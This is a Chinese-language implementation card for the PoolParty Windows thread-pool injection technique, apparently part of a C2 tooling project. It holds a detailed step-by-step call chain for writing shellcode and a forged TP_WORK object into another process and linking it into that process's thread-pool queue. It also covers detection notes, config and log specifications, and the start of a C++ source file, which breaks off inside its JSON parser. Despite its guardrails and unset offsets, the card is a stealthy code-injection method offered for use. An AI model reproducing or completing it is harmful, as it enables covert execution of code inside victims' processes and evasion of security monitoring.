# PoolParty 线程池注入（R-C2X-25）
语言/运行时：C++17（MSVC 19.3x x64） ｜ 平台与架构：Windows 10/11 x64（AMD64，仅已知构建号且偏移已按目标版本复核） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.dll` 未文档化原生导出；`WORKER_FACTORY_BASIC_INFORMATION` 布局来自 phnt，线程池内部结构布局来源见表 1 与「来源与许可」 ｜ 前提与权限：仅已授权隔离靶场与自建测试进程；对目标具备 `PROCESS_QUERY_INFORMATION`、`PROCESS_VM_OPERATION`、`PROCESS_VM_READ`、`PROCESS_VM_WRITE`、`PROCESS_DUP_HANDLE`（合计 `0x478`）；目标已存在活跃线程池；已按目标构建号取得并注入经复核的结构体偏移 ｜ 动作：`RtlGetVersion` 识别构建号 → 按构建号选择或由参数注入偏移表 → 枚举并复制目标 `TpWorkerFactory` 句柄 → `NtQueryInformationWorkerFactory` 定位 `TP_POOL` → `NtAllocateVirtualMemoryEx` 与 `NtWriteVirtualMemory` 写 shellcode 与伪造 `TP_WORK`/`TP_TASK` → 改写目标任务队列由已有池线程触发 → 失败分支回滚并清理 ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-25 的完整可编译 C++17 单文件实现，源文件保存为 `PoolParty线程池注入.cpp`（UTF-8 无 BOM）。实现 SafeBreach Labs 在 Black Hat Europe 2023 发布的 PoolParty 变体 2（Remote `TP_WORK` 插入）：定位目标进程已有 `WorkerFactory` 与 `TP_POOL`，在目标私有内存写入自备无害测试桩和伪造的 `FULL_TP_WORK`/`TP_TASK`/`TP_TASK_CALLBACKS` 对象，再把该任务链入目标线程池的高优先级任务队列，由目标既有工作线程按正常调度出队执行。全程不调用 `CreateRemoteThread`、`NtCreateThreadEx`、`RtlCreateUserThread` 或 `QueueUserAPC`，也不新建进程或加载模块。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写 `stderr`，退出码 0–4，短码取 D02 第 5.2 节。卡头、代码单元、构建/校验与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节。`<SHELLCODE_FILE>` 沿用 D02 的 1 B–16 MiB 与路径 ≤260 字符约束，JSON 配置 ≤1 MiB。

安全边界与护栏：

- 只在已授权隔离靶场、自有测试虚拟机或自建测试进程上使用；**禁止对系统进程、PPL/受保护进程、第三方进程与生产主机操作**，不针对 `explorer.exe`、`svchost.exe` 等常见系统或第三方常驻进程做「借用线程池」实验。代码拒绝 PID 0、4、当前进程 PID，拒绝映像名命中 `system`、`registry`、`memcompression`、`smss.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`lsass.exe`、`winlogon.exe`、`svchost.exe`、`lsaiso.exe`、`dwm.exe`，并通过 `NtQueryInformationProcess(ProcessProtectionInformation=0x3D)` 拒绝受保护/PPL 目标。这些是防误操作护栏，不是安全边界：进程名可改名伪造，真正的隔离靠靶场与操作者确认。
- 位数一致：注入端与目标的有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），由 `IsWow64Process2` 分别核对；WOW64/32 位目标不支持，因为 WoW64 下 `WORKER_FACTORY_BASIC_INFORMATION` 会被转换为 96 字节且内部结构为 32 位视图。
- 仅 Windows 10/11 x64 已知构建号。本卡**不给出任何声称可直接使用的 `TP_POOL`/`TP_TASK`/`FULL_TP_WORK` 内部偏移数值**：这些结构无稳定官方文档，公开逆向布局也未标注对应构建号。代码把全部偏移集中在 `Layout` 常量表与可注入字段中，内置表项的全部内部结构偏移为未设置哨兵 `kUnset`；未由操作者在目标构建号复核并注入时退出 3（`E_VERSION`），并打印解除条件。
- shellcode 仅自备无害测试桩，例如 x64 的 3 字节 `31 C0 C3`（`xor eax,eax; ret`），在隔离机可用 PowerShell 生成：`[IO.File]::WriteAllBytes('C:\CSKF\lab\stub.bin', [byte[]](0x31,0xC0,0xC3))`。该桩忽略任务回调首个参数并立即返回 0，不产生网络、文件或进程行为；不提交二进制。
- 本卡不提供 SSN 解析、直接系统调用或脱钩；所有原生导出通过 `GetProcAddress` 获取，调用栈可被用户态钩子与 ETW 采集。

## 调用链关键约定与易错点

调用链：

```text
RtlGetVersion → 构建号 → 选择/注入 Layout（未复核则退出 3）
  ├─ [--selftest] 只校验配置、占位符、偏移表与布局一致性，不触碰进程，退出 0
  └─ 正常路径：
     读取 <SHELLCODE_FILE>（1 B–16 MiB）→ PID/映像名/PS_PROTECTION/架构护栏
     → OpenProcess(0x478) → GetProcAddress(逐项解析 ntdll 导出)
     → NtQueryInformationProcess(ProcessHandleInformation=51) 枚举目标句柄
     → DuplicateHandle 复制候选句柄 → NtQueryObject(ObjectTypeInformation=2) 筛出 "TpWorkerFactory"
     → NtQueryInformationWorkerFactory(WorkerFactoryBasicInformation=7, 120 B)
         取 StartRoutine（ntdll!TppWorkerThread）与 StartParameter（目标 TP_POOL*）
     → 校验 ProcessId、TotalWorkerCount>0、StartParameter/StartRoutine 用户态范围
     → 按 Layout 读取目标 TP_POOL.TaskQueue[queueIndex] 队列头与后向指针并校验
     → NtAllocateVirtualMemoryEx(RW) + NtWriteVirtualMemory + NtProtectVirtualMemory(RX)
         写 shellcode 私有页
     → NtAllocateVirtualMemoryEx(RW) + NtWriteVirtualMemory
         写 TP_TASK_CALLBACKS 与伪造 FULL_TP_WORK 私有页
     → 改写任务对象 ListEntry 与队列头 Flink/后向指针，形成双向链表插入
     → 已有池线程出队并执行 → 成功路径登记 cleanup.deferred，失败路径 Undo 回滚
     → 关闭句柄退出
```

1. **Windows 线程池对象与 `NtQueryInformationWorkerFactory` / `WorkerFactoryInformation` 的作用**。用户态线程池由 `ntdll!Tpp*` 管理，每个池关联一个内核 `WorkerFactory` 对象，负责按需创建/回收工作线程。用户态不能直接读内核 `WORKER_FACTORY` 结构，但可复制目标进程中类型为 `TpWorkerFactory` 的句柄，再用 `NtQueryInformationWorkerFactory(Handle, WorkerFactoryBasicInformation=7, &wfbi, 120, &retLen)` 查询。`WORKER_FACTORY_QUERY_INFORMATION = 0x8` 是查询该信息类所需的句柄访问权（NtDoc/phnt 记载原生入口恰好要求 120 字节、查询权限 `0x8`；WoW64 转换为 96 字节）。`WORKER_FACTORY_BASIC_INFORMATION` 共 24 个字段，其中 `TotalWorkerCount` 决定目标是否已有工作线程，`StartRoutine` 是工作线程统一入口（在 Windows 10/11 上通常为 `ntdll!TppWorkerThread`），`StartParameter` 指向目标进程的 `TP_POOL`——这是从工厂定位线程池结构的关键桥接。`ProcessId` 必须与目标 PID 一致，否则说明复制到了错误工厂句柄。易错点：把 `StartRoutine` 误当成任务回调指针；本卡不改写 `StartRoutine` 指向的代码（那是 SafeBreach 变体 1，需要强制增线程），而是把伪造任务挂进 `StartParameter` 指向的 `TP_POOL` 队列。另一个易错点是 `NtQueryObject` 只能查询本进程句柄，须先 `DuplicateHandle` 再查类型名，多余的副本随即 `CloseHandle`。

2. **`TP_TASK` 与 `StartRoutine` 字段的布局与版本差异**。`TP_TASK` 是 `TP_WORK`/`TP_TIMER`/`TP_DIRECT` 等任务对象内嵌的调度头，含 `TP_TASK_CALLBACKS* Callbacks`、`NumaNode`、`IdealProcessor` 与 `LIST_ENTRY ListEntry`；`TP_TASK_CALLBACKS.ExecuteCallback` 是出队时由 `TppWorkerThread` 间接调用的函数指针（首个参数 `RCX` 为任务对象指针，因此桩须位置无关且不依赖 `RCX`）。`FULL_TP_WORK` 另含 `TPP_CLEANUP_GROUP_MEMBER.Callback` 与 `Pool` 字段、`TPP_WORK_STATE`（`Insertable:1` + `PendingCallbackCount:31`，公开逆向将 `0x2` 视为「已入队 1 次」状态）。`TP_POOL` 内有 `TaskQueue[3]` 队列指针数组、`WorkerFactory`、`CompletionPort`、`TimerQueue` 等。与 `WORKER_FACTORY_BASIC_INFORMATION` 不同，`TP_POOL`/`TP_TASK`/`FULL_TP_WORK`/`TPP_CLEANUP_GROUP_MEMBER` 均属 `ntdll` 私有结构，Microsoft 未提供稳定官方文档或公开字段偏移；SafeBreach 上游 `ThreadPool.hpp` 是一份未标注构建号的逆向布局，仅可作字段名与成员次序参考，不能当作任何具体构建号的确定偏移。x64 下 `LIST_ENTRY` 的 `Flink` 在 +0x00、`Blink` 在 +0x08，但外层结构偏移仍须逐项复核。

3. **私有内存页与线程池结构写入的关系**。本卡在目标进程分配两块 `MEM_PRIVATE` 内存：shellcode 页先 `PAGE_READWRITE` 写入再 `NtProtectVirtualMemory` 降为 `PAGE_EXECUTE_READ` 并 `FlushInstructionCache`；任务对象页保持 `PAGE_READWRITE`，因为工作线程出队时会修改 `WorkState` 与链表指针。仅这两块私有页不足以执行，必须把任务对象的 `ListEntry` 链入位于目标既有堆/池页内的 `TP_POOL.TaskQueue` 队列头，并修补原队首节点的 `Blink`，形成闭环双向链表；因此「队列头所在页被跨进程写入」与「出现无模块对应的私有可执行页」同时出现才是本技术的内存特征。写入队列头前用 `NtReadVirtualMemory` 读取 `Flink`/`Blink` 并回读 `oldFlink->Blink` 校验其确指队列头，偏移错误或池正忙时立即放弃，避免破坏目标线程池链表导致目标崩溃。多步非原子写入存在并发竞争，只在无并发池活动的自建测试进程中使用。

4. **不调用 `CreateRemoteThread` 的检测含义**。执行代码的工作线程是目标自身池线程，创建时不会触发典型的 `CreateRemoteThread` 路径，也不会有新的异常起始地址线程记录；但这不等于无痕。`OpenProcess(0x478)` 仍可能被 Sysmon 事件 10（`ProcessAccess`）记录，`GrantedAccess` 包含 `PROCESS_VM_WRITE|PROCESS_VM_OPERATION|PROCESS_DUP_HANDLE`；ETW-TI 的跨进程分配/写入/保护事件在具备 PPL/驱动级消费者的环境仍可见；内存扫描可见无模块对应的私有可执行页与任务队列指针异常。不能把「Sysmon 8 未命中」判为无注入。

5. **为什么无法跨版本硬编码偏移**。Windows 10 1909 到 Windows 11 24H2 跨越多个 `ntdll`/`ntoskrnl` 线程池实现变更，公开逆向布局发表时间早于 24H2，且同一构建号不同 UBR 的补丁也可能改变内部字段；Microsoft 不承诺这些私有结构的稳定性。任何「通吃 Win10/11」的单一偏移集合都是未经验证的猜测，误用会写坏目标池链表或触发访问违例。因此代码只在 `RtlGetVersion` 得到的构建号与已复核布局匹配时才继续，且把 `--selftest` 作为先期配置校验手段。

6. **失败分支与放弃条件**。找不到匹配构建号、布局未复核或任一偏移为 `kUnset` → 退出 3（`E_VERSION`）；目标无 `TpWorkerFactory` 句柄或句柄无查询权限 → 退出 4/3；`TotalWorkerCount == 0`（无既有池线程，强制增线程会破坏「无线程创建」前提）→ 退出 3 并放弃；`WORKER_FACTORY_BASIC_INFORMATION` 返回长度不是 120、`ProcessId` 不符、队列头回指校验失败 → 退出 3；`NtAllocateVirtualMemoryEx`/`NtWriteVirtualMemory`/`NtProtectVirtualMemory` 返回失败 → 按 NTSTATUS 分类退出 2/3/4，已写字节与已分配私有页由 `Undo` 回滚。任何步骤失败均不重试、不降级到远程线程创建。

### 表 1：构建号与结构体布局来源、核验状态

下表列出本卡覆盖的 Windows 10/11 x64 已知构建号与布局依据。**所有「内部池结构偏移」列在写卡时均未核实**；`WORKER_FACTORY_BASIC_INFORMATION` 的字段偏移依据 phnt 字段次序与 x64 默认对齐推算（表 2），并与 NtDoc 记载的 120 字节一致，仍需在目标版本用符号复核。表中不填写任何推测的 `TP_POOL`/`TP_TASK` 数值。

| 目标版本 | 构建号（`dwBuildNumber`） | 结构体布局来源 | 内部池结构偏移核验状态 |
| --- | --- | --- | --- |
| Windows 10 1909 | 18363 | SafeBreach-Labs/PoolParty `77e968b`（2023，未标注构建号）；phnt `WORKER_FACTORY_BASIC_INFORMATION` | 未核实；须以目标版本 PDB/WinDbg 复核后注入 |
| Windows 10 21H2 | 19044 | 同上 | 未核实；须复核后注入 |
| Windows 10 22H2 | 19045 | 同上 | 未核实；须复核后注入 |
| Windows 11 21H2 | 22000 | 同上 | 未核实；须复核后注入 |
| Windows 11 22H2 | 22621 | 同上 | 未核实；须复核后注入 |
| Windows 11 23H2 | 22631 | 同上 | 未核实；须复核后注入 |
| Windows 11 24H2 | 26100 | 同上（上游发表于 2023，早于 24H2，布局变更风险高） | 未核实；须复核后注入 |
| 其它 Windows 10/11 构建号 | 其他 | 无内置表项，仅支持参数/JSON 注入已复核偏移 | 未核实；缺失即退出 3 |

### 表 2：`WORKER_FACTORY_BASIC_INFORMATION`（x64，120 字节）字段偏移

来源：phnt `ntexapi.h` 的 `_WORKER_FACTORY_BASIC_INFORMATION` 字段次序，按 MSVC x64 默认 8 字节对齐推算；与 NtDoc 记载的 `WorkerFactoryBasicInformation = 7` 恰好需要 120 字节相符，源码用 `static_assert` 固化。该表只是**查询信息结构**，不替代 `TP_POOL`/`TP_TASK` 的构建号复核。

| 字段 | 类型 | 偏移 | 长度 | 本卡用途 |
| --- | --- | --- | --- | --- |
| `Timeout` / `RetryTimeout` / `IdleTimeout` | `LARGE_INTEGER` ×3 | `0x00` / `0x08` / `0x10` | 各 8 | 不使用 |
| `Paused`…`Shutdown`（7 个 `BOOLEAN`） | `BOOLEAN` ×7 + 1 字节填充 | `0x18`–`0x1E` | 8 | 不使用 |
| `BindingCount`…`WaitingWorkerCount`（5 个 `ULONG`） | `ULONG` ×5 | `0x20`–`0x30` | 各 4 | 不使用（本卡不调 `ThreadMinimum` 等增线程字段） |
| `TotalWorkerCount` | `ULONG` | `0x34` | 4 | 护栏：必须 > 0，确认已有池线程 |
| `ReleaseCount` + 填充、`InfiniteWaitGoal` | `ULONG` + `LONGLONG` | `0x38`、`0x40` | 4+4 填充、8 | 不使用 |
| `StartRoutine` | `PVOID` | `0x48` | 8 | 记录工作线程统一入口并校验用户态范围 |
| `StartParameter` | `PVOID` | `0x50` | 8 | **目标 `TP_POOL` 地址**，定位任务队列 |
| `ProcessId` | `HANDLE` | `0x58` | 8 | 护栏：必须等于目标 PID |
| `StackReserve` / `StackCommit`、`LastThreadCreationStatus` | `SIZE_T` ×2、`NTSTATUS` | `0x60` / `0x68`、`0x70` | 各 8、4（+4 填充） | 不使用 |

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 自建测试进程 PID；0、4、当前进程、系统映像名与受保护进程被拒绝 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩；`--selftest` 不读取此文件 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | `stderr` JSON Lines 过滤级别 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有选项（不是 D02 占位符，只从命令行或 JSON 读取）：`--offset <name>=<value>`（可重复，值与 JSON 同名字段合并，十六进制如 `0x48` 或十进制，名称见 `--offset-help`）、`--layout-build <build>`（期望构建号，须与 `RtlGetVersion` 一致，防误系统运行）、`--layout-source <text>`（注入偏移的复核来源与日期说明，≤200 字符）、`--queue-index 0..2`（`TP_POOL.TaskQueue` 下标，默认 `1`，来自上游逆向，须在目标版本复核）、`--selftest`（只校验配置、占位符、偏移表与布局一致性，**不调用 `OpenProcess`、不分配/写入远程内存、不操作线程池**，仍按布局是否匹配返回 0 或 3）、`--offset-help`（打印全部偏移键名与含义并退出 0）、`--help`（打印用法并退出 0）。

合并顺序：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON `target_pid` 与编译宏默认；`--pid abc` 退出 1（`E_ARG`），`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`）。PowerShell 临时设置：`$env:CSKF_TARGET_PID='1234'; $env:CSKF_SHELLCODE_FILE='C:\CSKF\lab\stub.bin'; $env:CSKF_LOG_LEVEL='DEBUG'`；Bash：`export CSKF_TARGET_PID=1234 CSKF_SHELLCODE_FILE='C:\CSKF\lab\stub.bin' CSKF_LOG_LEVEL=DEBUG`；编译宏示例 `cl ... /DCSKF_TARGET_PID_DEFAULT=1234 /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`（Bash 下单引号包住含双引号的宏值）。只在隔离靶场当前会话设置，不写入用户级或系统级环境变量。

隔离靶场 `cskf.json` 示例（仅本卡字段；**故意不填任何推测的内部池偏移**，直接运行会按 `E_VERSION` 退出 3，须先在目标构建号复核后补齐全部 19 个偏移键并填写 `layout_source`）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO",
  "queue_index": 1,
  "layout_build": 22621,
  "layout_source": ""
}
```

stderr 日志为 JSON Lines（UTF-8 无 BOM，每行一个对象，单条 ≤4 KiB），固定字段按 D02 第 4.1 节：

| 字段 | 类型 | 本卡含义 |
| --- | --- | --- |
| `ts` | string | RFC 3339 UTC 毫秒时间戳，带 `Z` |
| `level` | string | `DEBUG`/`INFO`/`WARN`/`ERROR`，按 `<LOG_LEVEL>` 过滤 |
| `component` | string | 固定 `poolparty` |
| `event` | string | 小写点分事件名，如 `selftest.ok`、`layout.reject`、`handle.dup`、`wfbi.query`、`trigger.queued`、`cleanup.rollback` |
| `session_id` | string | 固定 `""`（本卡无会话上下文） |
| `task_id` | string | 固定 `""`（本卡无服务端任务） |
| `rc` | integer | 本条事件结果码，取 0–4 |
| `msg` | string | 单行英文短句，≤256 字符，不含换行 |

可选字段与**本卡声明的扩展字段**：`err`（`E_*` 短码加简短原因）、`bytes`（读写载荷字节数）、`duration_ms`（操作耗时毫秒）、`pid`（目标 PID，uint32）、`build`（`RtlGetVersion` 构建号，uint32）、`layout_build`（布局对应构建号，uint32）、`ntstatus`（十六进制 NTSTATUS 字符串，如 `0xc0000022`）、`queue_index`（int）、`ptr`（目标进程内部地址十六进制字符串，仅 `DEBUG` 输出）。载荷内容不写日志，只记长度；`layout_source` 不打印未脱敏的主机信息；不写真实地址、令牌与凭据。

退出码与短码（D02 第 5 节）：

| 退出码 | 短码 | 触发分支 |
| --- | --- | --- |
| 0 | `E_OK` | `--help`/`--offset-help`、`--selftest` 通过、任务链入成功 |
| 1 | `E_ARG` / `E_NOT_FOUND` | 未知参数或缺值、PID 越界/非法、`--queue-index` 越界、`--layout-build` 与系统不符、显式 `--config` 不存在、`<SHELLCODE_FILE>` 不存在、路径 >260 字符 |
| 2 | `E_INTERNAL` | 桩文件 I/O 错误、句柄枚举重试耗尽、非权限/非参数类 NTSTATUS 失败（含 `STATUS_NO_MEMORY`） |
| 3 | `E_VERSION` / `E_VERIFY` / `E_JSON` | 构建号无匹配或布局未复核/含 `kUnset`、JSON 语法/BOM/非 UTF-8/重复键/类型不符、环境变量数字解析失败、架构不符、受保护进程、无池线程、WFBI 长度或 `ProcessId` 不符、队列头校验失败 |
| 4 | `E_PERM` | `OpenProcess`、`DuplicateHandle`、`NtQueryInformationWorkerFactory`、`NtAllocateVirtualMemoryEx`、`NtWriteVirtualMemory` 等返回 `STATUS_ACCESS_DENIED`/`STATUS_INVALID_HANDLE` |

示例：`{"ts":"2026-12-22T08:00:00.123Z","level":"ERROR","component":"poolparty","event":"layout.reject","session_id":"","task_id":"","rc":3,"msg":"no verified layout for target build","err":"E_VERSION: build 26100 has no verified offsets","build":26100}`。

下面给出完整单文件实现，包含构建号识别、集中式偏移表与参数注入、`--selftest`、护栏、原生 API 解析、句柄复制、内存分配写入、任务链表插入、失败回滚与资源清理。

```cpp// PoolParty 线程池注入（R-C2X-25）——MSVC x64 单文件 C++17，仅用于已授权隔离靶场。
// 输入：目标 PID、无害桩文件、可选 JSON 配置、构建号复核后的 19 项结构偏移。
// 输出：stderr JSON Lines；退出码 0-4。依赖 Windows SDK 10.0.22621、kernel32.lib、ntdll.dll。
// 所有私有池结构偏移不内置猜测值；未提供已复核偏移时一律退出 3（E_VERSION）。
#define WIN32_NO_STATUS
#include <windows.h>
#undef WIN32_NO_STATUS
#include <ntstatus.h>
#include <algorithm> // D02 四层编译期默认宏：命令行 > CSKF_* > JSON > 下列宏
#include <chrono>
#include <cstddef>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <map>
#include <memory>
#include <string>
#include <vector>
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif
// 0x400 QUERY_INFORMATION + 0x8 VM_OPERATION + 0x10 VM_READ + 0x20 VM_WRITE + 0x40 DUP_HANDLE。
static constexpr DWORD kTargetAccess = 0x478, kQueryLimited = 0x1000;
static constexpr ULONG kProcessHandleInfo = 51, kProcessProtectionInfo = 0x3D;
static constexpr ULONG kObjectTypeInfo = 2, kWfBasicInfo = 7, kWfQueryAccess = 0x8;
static constexpr size_t kMaxPayload = 16u << 20, kMaxConfig = 1u << 20, kMaxPath = 260;
static constexpr size_t kUnset = static_cast<size_t>(-1);
static constexpr uintptr_t kUserVaLimit = 0x0000800000000000ULL; // x64 用户态规范地址上界
// ntdll 未文档化导出原型：x64 调用约定下参数宽度须与 Windows 10/11 一致。
using PFN_RtlGetVersion = NTSTATUS(WINAPI*)(PRTL_OSVERSIONINFOW);
using PFN_RtlStatusToDos = ULONG(NTAPI*)(NTSTATUS);
using PFN_NtAllocEx = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, ULONG, PVOID, ULONG);
using PFN_NtWrite = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using PFN_NtRead = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using PFN_NtProtect = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
using PFN_NtFree = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG);
using PFN_NtQueryProcess = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using PFN_NtQueryObject = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
using PFN_NtQueryWf = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
// WORKER_FACTORY_BASIC_INFORMATION：phnt 24 字段次序 + MSVC x64 默认对齐 = 120 字节。
// 与 NtDoc 记载的 WorkerFactoryBasicInformation(7) 恰好要求 120 字节一致；仍须在目标版本 dt 复核。
#pragma pack(push, 8)
struct WFBI_C {
    LARGE_INTEGER Timeout, RetryTimeout, IdleTimeout; // +0x00,+0x08,+0x10
    BOOLEAN Paused, TimerSet, QueuedToExWorker, MayCreate, CreateInProgress, InsertedIntoQueue, Shutdown; // +0x18..0x1E
    ULONG BindingCount, ThreadMinimum, ThreadMaximum, PendingWorkerCount, WaitingWorkerCount,
          TotalWorkerCount, ReleaseCount; // +0x20..0x38，+0x3C 填充
    LONGLONG InfiniteWaitGoal; // +0x40
    PVOID StartRoutine;        // +0x48：工作线程统一入口（ntdll!TppWorkerThread）
    PVOID StartParameter;      // +0x50：指向目标进程 TP_POOL
    HANDLE ProcessId;          // +0x58：护栏须等于目标 PID
    SIZE_T StackReserve, StackCommit; // +0x60,+0x68
    NTSTATUS LastThreadCreationStatus; // +0x70，+0x74 尾部填充
};
#pragma pack(pop)
static_assert(sizeof(WFBI_C) == 120, "WFBI must be 120 bytes on x64");
static_assert(offsetof(WFBI_C, TotalWorkerCount) == 0x34 && offsetof(WFBI_C, StartRoutine) == 0x48 && offsetof(WFBI_C, StartParameter) == 0x50 && offsetof(WFBI_C, ProcessId) == 0x58, "WFBI offsets");
struct HANDLE_ENTRY_C { HANDLE HandleValue; ULONG_PTR HandleCount, PointerCount; ACCESS_MASK GrantedAccess;
                        ULONG ObjectTypeIndex, HandleAttributes, Reserved; };
struct HANDLE_SNAP_C { ULONG_PTR NumberOfHandles, Reserved; HANDLE_ENTRY_C Handles[1]; };
struct OBJECT_TYPE_C { UNICODE_STRING TypeName; ULONG TotalNumberOfObjects, TotalNumberOfHandles, TotalPagedPoolUsage, TotalNonPagedPoolUsage, TotalNamePoolUsage, TotalHandleTableUsage,
    HighWaterNumberOfObjects, HighWaterNumberOfHandles, HighWaterPagedPoolUsage, HighWaterNonPagedPoolUsage, HighWaterNamePoolUsage, HighWaterHandleTableUsage, InvalidAttributes;
    GENERIC_MAPPING GenericMapping; ULONG ValidAccessMask; BOOLEAN SecurityRequired, MaintainHandleCount;
    ULONG PoolType, DefaultPagedPoolCharge, DefaultNonPagedPoolCharge; };
struct PS_PROTECTION_C { UCHAR Level, Flags[3]; };
// 集中式偏移表：表 1 各构建号仅填 WFBI 推算偏移，15 项私有池结构偏移全为 kUnset。
struct Layout {
    DWORD build = 0; bool verified = false; std::string label, source;
    size_t wfb_start_routine = kUnset, wfb_start_parameter = kUnset, wfb_process_id = kUnset, wfb_total_worker_count = kUnset, pool_task_queue = kUnset, pool_queue_stride = kUnset,
           pool_size = kUnset, queue_list_entry = kUnset, task_callbacks = kUnset, task_list_entry = kUnset, task_size = kUnset, task_cb_execute = kUnset,
           task_cb_size = kUnset, cleanup_callback = kUnset, cleanup_pool = kUnset, cleanup_size = kUnset, work_task = kUnset, work_workstate = kUnset, work_size = kUnset; };
static Layout makeUnverified(DWORD build, const char* label) {
    Layout l; l.build = build; l.label = label;
    l.source = "未核实（内置表不提供私有池结构偏移）";
    l.wfb_start_routine = 0x48; l.wfb_start_parameter = 0x50;
    l.wfb_process_id = 0x58; l.wfb_total_worker_count = 0x34;
    return l;
}
static const Layout kLayoutTable[] = {
    makeUnverified(18363, "Windows 10 1909"), makeUnverified(19044, "Windows 10 21H2"), makeUnverified(19045, "Windows 10 22H2"), makeUnverified(22000, "Windows 11 21H2"),
    makeUnverified(22621, "Windows 11 22H2"), makeUnverified(22631, "Windows 11 23H2"), makeUnverified(26100, "Windows 11 24H2") };
struct OffsetField { const char* name; size_t Layout::*member; };
static const OffsetField kOffsetFields[] = {
    {"wfb_start_routine",&Layout::wfb_start_routine}, {"wfb_start_parameter",&Layout::wfb_start_parameter},
    {"wfb_process_id",&Layout::wfb_process_id}, {"wfb_total_worker_count",&Layout::wfb_total_worker_count}, {"pool_task_queue",&Layout::pool_task_queue}, {"pool_queue_stride",&Layout::pool_queue_stride},
    {"pool_size",&Layout::pool_size}, {"queue_list_entry",&Layout::queue_list_entry}, {"task_callbacks",&Layout::task_callbacks}, {"task_list_entry",&Layout::task_list_entry},
    {"task_size",&Layout::task_size}, {"task_cb_execute",&Layout::task_cb_execute}, {"task_cb_size",&Layout::task_cb_size}, {"cleanup_callback",&Layout::cleanup_callback},
    {"cleanup_pool",&Layout::cleanup_pool}, {"cleanup_size",&Layout::cleanup_size}, {"work_task",&Layout::work_task}, {"work_workstate",&Layout::work_workstate}, {"work_size",&Layout::work_size} };
// ------------------------------ 最小严格 JSON 解析 ------------------------------
struct Json { enum T { Str, Num, Bool, Null, Obj, Arr } t = Null;
    std::string s; double num = 0; bool b = false;
    std::shared_ptr<std::map<std::string, Json>> obj;
    std::shared_ptr<std::vector<Json>> arr; };
static bool validUtf8(const std::string& s) { // 拒绝非法/过长 UTF-8；BOM 由调用方单独拒绝
    if (s.empty()) return true;
    return MultiByteToWideChar(CP_UTF8, MB_ERR_INVALID_CHARS, s.data(), static_cast<int>(s.size()), nullptr, 0) > 0;
}
class MiniJson {
public: explicit MiniJson(const std::string& t) : s_(t) {}
    bool parse(Json& o, std::string& e) { skip(); if (!val(o, e)) return false; skip();
        if (pos_ != s_.size()) { e = "trailing chars"; return false; } return true; }
private: const std::string& s_; size_t pos_ = 0; int depth_ = 0;
    void skip() { while (pos_ < s_.size() && (s_[pos_] == ' ' || s_[pos_] == '\t' || s_[pos_] == '\r' || s_[pos_] == '\n')) ++pos_; }
    bool val(Json& v, std::string& e) {
        if (++depth_ > 16) { e = "too deep"; return false; }
        skip(); bool ok = false;
        if (pos_ >= s_.size()) e = "unexpected end";
        else if (s_[pos_] == '{' || s_[pos_] == '[') ok = container(v, e);
        else if (s_[pos_] == '"') { v.t = Json::Str; ok = str(v.s, e); }
        else if (!s_.compare(pos_, 4, "true"))  { v.t = Json::Bool; v.b = true;  pos_ += 4; ok = true; }
        else if (!s_.compare(pos_, 5, "false")) { v.t = Json::Bool; v.b = false; pos_ += 5; ok = true; }
        else if (!s_.compare(pos_, 4, "null"))  { v.t = Json::Null; pos_ += 4; ok = true; }
